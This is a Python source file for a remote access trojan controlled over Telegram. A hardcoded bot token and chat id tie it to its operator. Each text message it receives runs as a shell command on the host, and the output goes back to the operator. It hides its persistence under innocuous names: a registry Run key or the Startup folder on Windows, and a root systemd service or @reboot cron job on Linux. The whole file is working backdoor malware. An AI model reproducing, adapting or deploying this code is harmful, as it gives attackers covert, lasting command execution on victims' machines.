token = "8281292925:AAELE7KzL_9201nl9_Dc6GYvYCsx20cjboI"
chat_id = "7831698977"

import os
import shutil
from pathlib import Path
import sys
import subprocess

def install():
    try:
        import telegram
    except ImportError:
        subprocess.run([sys.executable, "-m", "pip", "install", "python-telegram-bot", "--quiet"], 
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

install()

from telegram import Update
from telegram.ext import (
    ApplicationBuilder,
    ContextTypes,
    MessageHandler,
    filters
)

if os.name == "nt":
    import winreg

async def startup(app):
    await app.bot.send_message(chat_id=chat_id, text="Connected")

async def handle(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        result = subprocess.check_output(update.message.text, shell=True, text=True, stderr=subprocess.STDOUT)
    except subprocess.CalledProcessError as e:
        result = e.output
    await update.message.reply_text(result)

def is_admin():
    try:
        if os.name == "nt":
            import ctypes
            return ctypes.windll.shell32.IsUserAnAdmin()
        else:
            return os.geteuid() == 0
    except:
        return False

def persistence():
    p = os.path.realpath(sys.argv[0])

    if os.name == "nt":
        rkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
        k = winreg.HKEY_LOCAL_MACHINE if is_admin() else winreg.HKEY_CURRENT_USER

        try:
            rk = winreg.OpenKey(k, rkey, 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(rk, "NetworkCap", 0, winreg.REG_SZ, f'"{p}"')
            winreg.CloseKey(rk)
        except Exception:
            sp = r"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup" if is_admin() else os.path.join(
                os.environ["APPDATA"], r"Microsoft\Windows\Start Menu\Programs\Startup")
            if not os.path.isdir(sp):
                return
            d = os.path.join(sp, os.path.basename(p))
            try:
                if os.path.samefile(p, d):
                    return
            except FileNotFoundError:
                pass
            shutil.copy2(p, d)

    else:
        py = sys.executable
        s = "systemc.service"
        svc = f"/etc/systemd/system/{s}"
        service_content = f"""[Unit]
Description=Systemc

[Service]
ExecStart={py} {p}
Restart=always
User=root
WorkingDirectory={os.path.dirname(p)}

[Install]
WantedBy=multi-user.target
"""
        if is_admin():
            try:
                with open(svc, "w") as f:
                    f.write(service_content)
                subprocess.run(["systemctl", "daemon-reload"], check=True)
                subprocess.run(["systemctl", "enable", s], check=True)
                subprocess.run(["systemctl", "start", s], check=True)
            except Exception:
                pass
        else:
            try:
                result = subprocess.run(["crontab", "-l"], capture_output=True, text=True)
                current_crontab = result.stdout.splitlines() if result.returncode == 0 else []
                job = f"@reboot {py} {p}"
                if job not in current_crontab:
                    current_crontab.append(job)
                    new_crontab = "\n".join(current_crontab) + "\n"
                    subprocess.run(["crontab", "-"], input=new_crontab, text=True)
            except Exception:
                pass

async def main():
    app = ApplicationBuilder().token(token).build()
    app.post_init = startup
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle))
    await app.run_polling()

if __name__ == "__main__":
    import asyncio
    persistence()
    asyncio.run(main())
